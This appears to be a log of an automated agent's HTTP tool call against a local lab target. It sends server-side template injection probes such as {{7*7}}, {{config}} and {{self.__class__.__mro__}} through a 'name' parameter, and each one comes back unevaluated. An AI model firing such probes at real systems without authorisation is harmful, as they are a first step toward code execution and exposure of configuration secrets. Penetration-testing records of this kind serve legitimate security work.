# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Identifier**: ssti_basic_payloads
- **Call ID**: 3JOF4HsgZEnkcstdlYuJkJJRAvY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32769
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /name/set?name=hello
    /name/set?name={{7*7}}
    /name/set?name={{config}}
    /name/set?name={{request.args}}
    /name/set?name={{self.__class__.__mro__}}
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /name/set?name=hello -> Status: 200, Size: 22 bytes
[info] [5/5] /name/set?name={{self.__class__.__mro__}} -> Status: 200, Size: 43 bytes
[info] [3/5] /name/set?name={{config}} -> Status: 200, Size: 27 bytes
[info] [2/5] /name/set?name={{7*7}} -> Status: 200, Size: 24 bytes
[info] [4/5] /name/set?name={{request.args}} -> Status: 200, Size: 33 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-774418788.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /name/set?name=hello
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:00:14 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 22

Hostname set to: hello

--- Request #5 ---
Path: /name/set?name={{self.__class__.__mro__}}
Status: 200
Size: 43 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:00:14 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 43

Hostname set to: {{self.__class__.__mro__}}

--- Request #3 ---
Path: /name/set?name={{config}}
Status: 200
Size: 27 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:00:14 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 27

Hostname set to: {{config}}

--- Request #2 ---
Path: /name/set?name={{7*7}}
Status: 200
Size: 24 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:00:14 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 24

Hostname set to: {{7*7}}

--- Request #4 ---
Path: /name/set?name={{request.args}}
Status: 200
Size: 33 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:00:14 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 33

Hostname set to: {{request.args}}


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /name/set?name=hello                               200      22        
[info] 5      /name/set?name={{self.__class__.__mro__}}          200      43        
[info] 3      /name/set?name={{config}}                          200      27        
[info] 2      /name/set?name={{7*7}}                             200      24        
[info] 4      /name/set?name={{request.args}}                    200      33        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
